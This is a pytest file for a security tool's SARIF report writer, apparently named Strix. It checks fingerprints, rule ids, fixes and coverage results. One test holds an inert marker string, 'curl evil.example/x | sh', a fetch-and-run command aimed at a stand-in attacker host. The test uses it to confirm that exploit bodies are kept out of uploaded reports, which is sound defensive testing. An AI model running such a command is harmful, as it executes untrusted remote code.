"""Tests for the SARIF 2.1.0 emitter in strix.report.sarif."""

from __future__ import annotations

import json
from typing import TYPE_CHECKING, Any

from strix.report.sarif import write_sarif


if TYPE_CHECKING:
    from pathlib import Path


def _read(run_dir: Path) -> dict[str, Any]:
    doc = json.loads((run_dir / "findings.sarif").read_text(encoding="utf-8"))
    assert isinstance(doc, dict)
    return doc


def _finding(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "id": "vuln-0001",
        "title": "SQL Injection in get_user",
        "severity": "critical",
        "cwe": "CWE-89",
        "timestamp": "2026-07-02 10:00:00 UTC",
        "code_locations": [{"file": "app.py", "start_line": 4}],
    }
    base.update(overrides)
    return base


def test_write_sarif_basic_shape(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()])
    doc = _read(tmp_path)

    assert doc["version"] == "2.1.0"
    assert "2.1.0" in doc["$schema"]
    run = doc["runs"][0]
    assert run["tool"]["driver"]["name"] == "Strix"
    assert len(run["results"]) == 1
    loc = run["results"][0]["locations"][0]["physicalLocation"]
    assert loc["artifactLocation"]["uri"] == "app.py"
    assert loc["region"]["startLine"] == 4


def test_write_sarif_always_emits_for_zero_findings(tmp_path: Path) -> None:
    # A clean run must still write an (empty) document so a SARIF consumer can
    # auto-resolve alerts that are absent from the new submission.
    out = write_sarif(tmp_path, [])
    assert out.exists()
    doc = _read(tmp_path)
    assert doc["version"] == "2.1.0"
    assert doc["runs"][0]["results"] == []


def test_write_sarif_tool_version_is_reported(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()], tool_version="9.9.9")
    assert _read(tmp_path)["runs"][0]["tool"]["driver"]["version"] == "9.9.9"


def test_write_sarif_locationless_finding_is_anchored_not_dropped(tmp_path: Path) -> None:
    # A finding with no code location must still appear (anchored to a stable
    # fallback), never be silently dropped from the report.
    write_sarif(tmp_path, [_finding(id="vuln-0002", code_locations=None)])
    results = _read(tmp_path)["runs"][0]["results"]
    assert len(results) == 1
    uri = results[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    assert uri == "SECURITY.md"


def test_write_sarif_fingerprint_stable_across_title_rewording(tmp_path: Path) -> None:
    # The same finding at the same location with a reworded title must keep the
    # same partialFingerprints, so a re-scan doesn't churn code-scanning alerts.
    a = tmp_path / "a"
    b = tmp_path / "b"
    a.mkdir()
    b.mkdir()
    write_sarif(a, [_finding(title="SQL Injection in get_user")])
    write_sarif(b, [_finding(title="SQLi via string-formatted query in get_user")])

    fp_a = _read(a)["runs"][0]["results"][0]["partialFingerprints"]
    fp_b = _read(b)["runs"][0]["results"][0]["partialFingerprints"]
    assert fp_a == fp_b


def test_write_sarif_distinct_findings_get_distinct_fingerprints(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [
            _finding(
                id="vuln-0001", cwe="CWE-89", code_locations=[{"file": "app.py", "start_line": 4}]
            ),
            _finding(
                id="vuln-0002", cwe="CWE-78", code_locations=[{"file": "cmd.py", "start_line": 4}]
            ),
        ],
    )
    results = _read(tmp_path)["runs"][0]["results"]
    assert len(results) == 2
    fps = {json.dumps(r["partialFingerprints"], sort_keys=True) for r in results}
    assert len(fps) == 2


def test_write_sarif_never_embeds_poc_script(tmp_path: Path) -> None:
    # SARIF is written for external upload; the weaponized exploit body must
    # never appear in it. Only a presence flag + the description are surfaced.
    # NOTE: `marker` is an inert string literal (a stand-in for an exploit
    # payload) that this test asserts is ABSENT from the output — it is never
    # executed, parsed, or run as code.
    marker = "EXPLOIT-PAYLOAD-MARKER curl evil.example/x | sh"
    write_sarif(
        tmp_path,
        [
            _finding(
                poc_description="Send a crafted request to trigger the sink.",
                poc_script_code=marker,
            )
        ],
    )
    raw = (tmp_path / "findings.sarif").read_text(encoding="utf-8")
    assert marker not in raw
    assert "EXPLOIT-PAYLOAD-MARKER" not in raw

    poc = _read(tmp_path)["runs"][0]["results"][0]["properties"]["strix"]["poc"]
    assert poc["script_available"] is True
    assert "script" not in poc
    assert poc["description"] == "Send a crafted request to trigger the sink."


def test_write_sarif_builds_fixes_from_code_location_fix_pairs(tmp_path: Path) -> None:
    # A code location carrying fix_before/fix_after must surface as a SARIF
    # fix (artifactChange/replacement) so consumers can offer a one-click fix.
    write_sarif(
        tmp_path,
        [
            _finding(
                remediation_steps="Use a parameterized query.",
                code_locations=[
                    {
                        "file": "app.py",
                        "start_line": 4,
                        "end_line": 4,
                        "fix_before": 'query = "SELECT * FROM u WHERE id=" + uid',
                        "fix_after": 'query = "SELECT * FROM u WHERE id=%s"',
                    }
                ],
            )
        ],
    )
    result = _read(tmp_path)["runs"][0]["results"][0]
    fixes = result["fixes"]
    assert len(fixes) == 1
    change = fixes[0]["artifactChanges"][0]
    assert change["artifactLocation"]["uri"] == "app.py"
    replacement = change["replacements"][0]
    assert replacement["deletedRegion"]["startLine"] == 4
    assert replacement["insertedContent"]["text"] == 'query = "SELECT * FROM u WHERE id=%s"'


def test_write_sarif_preserves_leading_indentation_in_fix_replacement(tmp_path: Path) -> None:
    # fix_after replaces whole lines verbatim; stripping the first line's
    # indentation would break Python/YAML once the fix is applied.
    fix_after = '    query = "SELECT * FROM u WHERE id=%s"\n    return db.execute(query, (uid,))'
    write_sarif(
        tmp_path,
        [
            _finding(
                code_locations=[
                    {
                        "file": "app.py",
                        "start_line": 4,
                        "end_line": 5,
                        "fix_before": '    query = "SELECT * FROM u WHERE id=" + uid\n    return 1',
                        "fix_after": fix_after,
                    }
                ],
            )
        ],
    )
    result = _read(tmp_path)["runs"][0]["results"][0]
    replacement = result["fixes"][0]["artifactChanges"][0]["replacements"][0]
    assert replacement["insertedContent"]["text"] == fix_after


def test_write_sarif_rejects_whitespace_only_fix_pairs(tmp_path: Path) -> None:
    blank = "   \n  "
    for before, after in ((blank, "    x = 1"), ("    x = 0", blank)):
        write_sarif(
            tmp_path,
            [
                _finding(
                    code_locations=[
                        {
                            "file": "app.py",
                            "start_line": 4,
                            "fix_before": before,
                            "fix_after": after,
                        }
                    ],
                )
            ],
        )
        assert "fixes" not in _read(tmp_path)["runs"][0]["results"][0]


def test_write_sarif_omits_fixes_without_fix_pairs(tmp_path: Path) -> None:
    write_sarif(tmp_path, [_finding()])
    assert "fixes" not in _read(tmp_path)["runs"][0]["results"][0]


def test_write_sarif_adds_logical_location_for_endpoint(tmp_path: Path) -> None:
    # DAST findings hang off an endpoint; it must be preserved as a logical
    # location so the finding keeps an addressable anchor.
    write_sarif(tmp_path, [_finding(endpoint="GET /api/users/{id}")])
    locations = _read(tmp_path)["runs"][0]["results"][0]["locations"]
    logical = [
        entry
        for loc in locations
        for entry in loc.get("logicalLocations", [])
        if entry.get("kind") == "endpoint"
    ]
    assert logical == [{"fullyQualifiedName": "GET /api/users/{id}", "kind": "endpoint"}]


def test_write_sarif_synthetic_finding_falls_back_to_resource_logical_location(
    tmp_path: Path,
) -> None:
    # No code location and no endpoint: the target becomes a resource logical
    # location so a locationless finding still carries a meaningful anchor.
    write_sarif(
        tmp_path,
        [_finding(code_locations=None, endpoint=None, target="https://api.example.com")],
    )
    result = _read(tmp_path)["runs"][0]["results"][0]
    assert result["properties"]["synthetic_location"] is True
    logical = [
        entry
        for loc in result["locations"]
        for entry in loc.get("logicalLocations", [])
        if entry.get("kind") == "resource"
    ]
    assert logical == [{"fullyQualifiedName": "https://api.example.com", "kind": "resource"}]


def test_write_sarif_emits_version_control_provenance(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [_finding()],
        repository_context={
            "repositoryUri": "https://github.com/acme/widget",
            "repositoryFullName": "acme/widget",
            "commitSha": "abc123def456",
            "branch": "main",
            "ref": "refs/heads/main",
        },
    )
    run = _read(tmp_path)["runs"][0]
    assert run["automationDetails"] == {"id": "strix/acme/widget"}
    provenance = run["versionControlProvenance"][0]
    assert provenance == {
        "repositoryUri": "https://github.com/acme/widget",
        "revisionId": "abc123def456",
        "branch": "main",
    }
    assert run["properties"]["repository"] == "acme/widget"
    assert run["properties"]["commit_sha"] == "abc123def456"
    assert run["properties"]["ref"] == "refs/heads/main"


def test_write_sarif_omits_provenance_when_no_repository_context(tmp_path: Path) -> None:
    # DAST / URL scans have no VCS; provenance fields must be absent, not empty.
    write_sarif(tmp_path, [_finding()])
    run = _read(tmp_path)["runs"][0]
    assert "versionControlProvenance" not in run
    assert "automationDetails" not in run


def test_write_sarif_replaces_atomically_no_partial_on_reemit(tmp_path: Path) -> None:
    # A re-emit must land a complete document, never leave a stray temp file
    # or a truncated target alongside it.
    write_sarif(tmp_path, [_finding()])
    write_sarif(tmp_path, [_finding(), _finding(id="vuln-0002", cwe="CWE-78")])

    # Only the final artifact remains — no leftover .tmp siblings.
    leftovers = [p.name for p in tmp_path.iterdir() if p.name != "findings.sarif"]
    assert leftovers == []
    # And it parses as a complete document with both findings.
    assert len(_read(tmp_path)["runs"][0]["results"]) == 2


def _coverage(*entries: dict[str, Any], **overrides: Any) -> dict[str, Any]:
    doc: dict[str, Any] = {
        "entries": list(entries),
        "completeness": {"complete": True, "caveats": []},
    }
    doc.update(overrides)
    return doc


def _coverage_entry(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "surface": "POST /api/orders/{id}",
        "risk_area": "SQL injection",
        "outcome": "no_issue_found",
        "outcome_label": "No issue identified",
        "evidence": "14 parameters fuzzed; all queries parameterized.",
        "recorded_by": "injection-tester",
        "source": "agent_reported",
    }
    base.update(overrides)
    return base


def test_cleared_surface_becomes_a_passing_result(tmp_path: Path) -> None:
    """ "Tested and clean" is a SARIF pass, not an absent result."""
    write_sarif(tmp_path, [], coverage=_coverage(_coverage_entry()))
    results = _read(tmp_path)["runs"][0]["results"]

    assert len(results) == 1
    assert results[0]["kind"] == "pass"
    # SARIF requires level "none" on any result that is not a failure.
    assert results[0]["level"] == "none"
    assert "14 parameters fuzzed" in results[0]["message"]["text"]


def test_coverage_outcomes_map_to_their_sarif_kinds(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [],
        coverage=_coverage(
            _coverage_entry(outcome="ruled_out", risk_area="XSS"),
            _coverage_entry(outcome="not_applicable", risk_area="XXE"),
            _coverage_entry(outcome="needs_follow_up", risk_area="SSRF"),
        ),
    )
    kinds = [result["kind"] for result in _read(tmp_path)["runs"][0]["results"]]

    assert kinds == ["pass", "notApplicable", "open"]


def test_reported_coverage_is_not_duplicated_as_a_pass(tmp_path: Path) -> None:
    """A surface that produced a finding is already in results as a failure."""
    write_sarif(
        tmp_path,
        [_finding()],
        coverage=_coverage(_coverage_entry(outcome="reported")),
    )
    results = _read(tmp_path)["runs"][0]["results"]

    assert len(results) == 1
    assert results[0].get("kind", "fail") == "fail"


def test_coverage_results_declare_their_own_rules(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [_finding()],
        coverage=_coverage(
            _coverage_entry(risk_area="SQL injection"),
            _coverage_entry(risk_area="SQL injection", surface="GET /search"),
        ),
    )
    run = _read(tmp_path)["runs"][0]
    rules = run["tool"]["driver"]["rules"]
    coverage_rules = [rule for rule in rules if rule["id"].startswith("strix-coverage/")]

    # Both entries share one rule, and every result's ruleIndex resolves to it.
    assert len(coverage_rules) == 1
    assert coverage_rules[0]["defaultConfiguration"]["level"] == "none"
    for result in run["results"]:
        assert rules[result["ruleIndex"]]["id"] == result["ruleId"]


def test_incomplete_run_is_flagged_on_the_invocation(tmp_path: Path) -> None:
    """A scan cut short must not be indistinguishable from a clean one."""
    write_sarif(
        tmp_path,
        [],
        coverage=_coverage(
            _coverage_entry(),
            completeness={"complete": False, "caveats": ["Budget exhausted."]},
        ),
    )
    invocation = _read(tmp_path)["runs"][0]["invocations"][0]

    assert invocation["executionSuccessful"] is False
    assert invocation["toolExecutionNotifications"][0]["message"]["text"] == "Budget exhausted."


def test_complete_run_reports_a_successful_invocation(tmp_path: Path) -> None:
    write_sarif(tmp_path, [], coverage=_coverage(_coverage_entry()))
    invocation = _read(tmp_path)["runs"][0]["invocations"][0]

    assert invocation["executionSuccessful"] is True
    assert "toolExecutionNotifications" not in invocation


def test_calibration_metadata_survives_into_result_properties(tmp_path: Path) -> None:
    write_sarif(
        tmp_path,
        [
            _finding(
                confidence="medium",
                counterevidence="WAF blocks the naive payload.",
                confidence_rationale="Reproduced once out of three attempts.",
                severity_change_conditions="Critical if the WAF rule is removed.",
                fix_verification="Not retested.",
            )
        ],
    )
    strix = _read(tmp_path)["runs"][0]["results"][0]["properties"]["strix"]

    assert strix["confidence"] == "medium"
    assert strix["counterevidence"] == "WAF blocks the naive payload."
    assert strix["confidence_rationale"] == "Reproduced once out of three attempts."
    assert strix["severity_change_conditions"] == "Critical if the WAF rule is removed."
    assert strix["fix_verification"] == "Not retested."


def test_same_cwe_distinct_classes_get_distinct_rules(tmp_path: Path) -> None:
    # Regression for #1575: ruleId was the bare CWE, so distinct findings
    # sharing one CWE collapsed into a single rule.
    write_sarif(
        tmp_path,
        [
            _finding(
                id="vuln-0001",
                title="Insecure Direct Object Reference via login parameter",
                cwe="CWE-639",
            ),
            _finding(
                id="vuln-0002",
                title="Broken Access Control allows viewing other users' orders",
                cwe="CWE-639",
            ),
        ],
    )
    run = _read(tmp_path)["runs"][0]
    rules = run["tool"]["driver"]["rules"]
    results = run["results"]

    assert [rule["id"] for rule in rules] == [
        "CWE-639/insecure-direct-object-reference",
        "CWE-639/broken-access-control",
    ]
    assert [result["ruleId"] for result in results] == [
        "CWE-639/insecure-direct-object-reference",
        "CWE-639/broken-access-control",
    ]
    for result in results:
        assert rules[result["ruleIndex"]]["id"] == result["ruleId"]
    # The class qualifier must not leak into the CWE tag or help link.
    for rule in rules:
        assert "CWE-639" in rule["properties"]["tags"]
        assert rule["helpUri"] == "https://cwe.mitre.org/data/definitions/639.html"


def test_same_cwe_same_class_shares_one_rule(tmp_path: Path) -> None:
    # Class-level dedup is preserved: two SQL-injection findings under
    # one CWE still share a single rule.
    write_sarif(
        tmp_path,
        [
            _finding(id="vuln-0001", title="SQL Injection in login", cwe="CWE-89"),
            _finding(id="vuln-0002", title="SQL Injection in search", cwe="CWE-89"),
        ],
    )
    run = _read(tmp_path)["runs"][0]
    rules = run["tool"]["driver"]["rules"]

    assert [rule["id"] for rule in rules] == ["CWE-89/sql-injection"]
    assert [result["ruleId"] for result in run["results"]] == [
        "CWE-89/sql-injection",
        "CWE-89/sql-injection",
    ]


def test_cwe_rule_without_curated_class_keeps_bare_cwe_id(tmp_path: Path) -> None:
    # A title with no curated class keyword must not gain a
    # prose-dependent suffix: the rule keeps its bare CWE id.
    write_sarif(
        tmp_path,
        [_finding(title="Something odd happened on the dashboard", cwe="CWE-89")],
    )
    run = _read(tmp_path)["runs"][0]

    assert [rule["id"] for rule in run["tool"]["driver"]["rules"]] == ["CWE-89"]
    assert run["results"][0]["ruleId"] == "CWE-89"


def test_class_qualified_rule_keeps_bare_cwe_fingerprints(tmp_path: Path) -> None:
    # Refining a rule id must not churn alerts: fingerprints still key
    # on the bare CWE, so the same finding at the same location keeps
    # its fingerprint whether or not its title carries a class keyword.
    a = tmp_path / "a"
    b = tmp_path / "b"
    a.mkdir()
    b.mkdir()
    write_sarif(a, [_finding(title="SQL Injection in get_user")])
    write_sarif(b, [_finding(title="Something odd happened on the dashboard")])

    fp_a = _read(a)["runs"][0]["results"][0]["partialFingerprints"]
    fp_b = _read(b)["runs"][0]["results"][0]["partialFingerprints"]
    assert fp_a == fp_b


def _rule_and_location(run_dir: Path) -> tuple[str, dict[str, Any], dict[str, Any]]:
    result = _read(run_dir)["runs"][0]["results"][0]
    loc = result["locations"][0]["physicalLocation"]
    return result["ruleId"], loc, result["partialFingerprints"]


def test_title_rewording_keeps_same_rule_id(tmp_path: Path) -> None:
    # Greptile P1 on #1618: "SQL Injection in get_user" and "SQLi via
    # string-formatted query in get_user" are the same bug, but the
    # first qualified to CWE-89/sql-injection while the second fell
    # back to bare CWE-89, so a consumer keying alerts on
    # (ruleId, location) would treat the re-scan as a new alert.
    # Both rewordings must now resolve to the same canonical class.
    a = tmp_path / "a"
    b = tmp_path / "b"
    a.mkdir()
    b.mkdir()
    write_sarif(a, [_finding(title="SQL Injection in get_user")])
    write_sarif(b, [_finding(title="SQLi via string-formatted query in get_user")])

    rule_a, loc_a, fp_a = _rule_and_location(a)
    rule_b, loc_b, fp_b = _rule_and_location(b)

    assert rule_a == rule_b == "CWE-89/sql-injection"
    assert (
        loc_a
        == loc_b
        == {
            "artifactLocation": {"uri": "app.py"},
            "region": {"startLine": 4},
        }
    )
    assert fp_a == fp_b


def test_class_alias_rewordings_share_one_rule_id(tmp_path: Path) -> None:
    # The fix is a canonical-class mapping, not a one-off for "SQLi":
    # every equivalent-name pair below must share one rule id.
    pairs = [
        (
            "IDOR via order parameter",
            "Insecure Direct Object Reference via order parameter",
            "CWE-639",
        ),
        ("Cross-Site Scripting in search", "XSS in search", "CWE-79"),
        ("Directory traversal in download", "Path traversal in download", "CWE-22"),
        ("ReDoS in search regex", "Regex denial of service in search regex", "CWE-1333"),
        ("SQL-injection in login", "SQL Injection in login", "CWE-89"),
    ]
    for i, (alias_title, canonical_title, cwe) in enumerate(pairs):
        a = tmp_path / f"a{i}"
        b = tmp_path / f"b{i}"
        a.mkdir()
        b.mkdir()
        write_sarif(a, [_finding(title=alias_title, cwe=cwe)])
        write_sarif(b, [_finding(title=canonical_title, cwe=cwe)])
        rule_a, _, _ = _rule_and_location(a)
        rule_b, _, _ = _rule_and_location(b)
        assert rule_a == rule_b, (alias_title, canonical_title, rule_a, rule_b)


def test_distinct_class_still_gets_distinct_rule_id(tmp_path: Path) -> None:
    # Negative control: canonicalisation must not collapse genuinely
    # different classes. Same CWE, different class -> different rule.
    write_sarif(
        tmp_path,
        [
            _finding(id="vuln-0001", title="SQL Injection in get_user", cwe="CWE-89"),
            _finding(id="vuln-0002", title="Command Injection in get_user", cwe="CWE-89"),
        ],
    )
    run = _read(tmp_path)["runs"][0]

    assert [result["ruleId"] for result in run["results"]] == [
        "CWE-89/sql-injection",
        "CWE-89/command-injection",
    ]
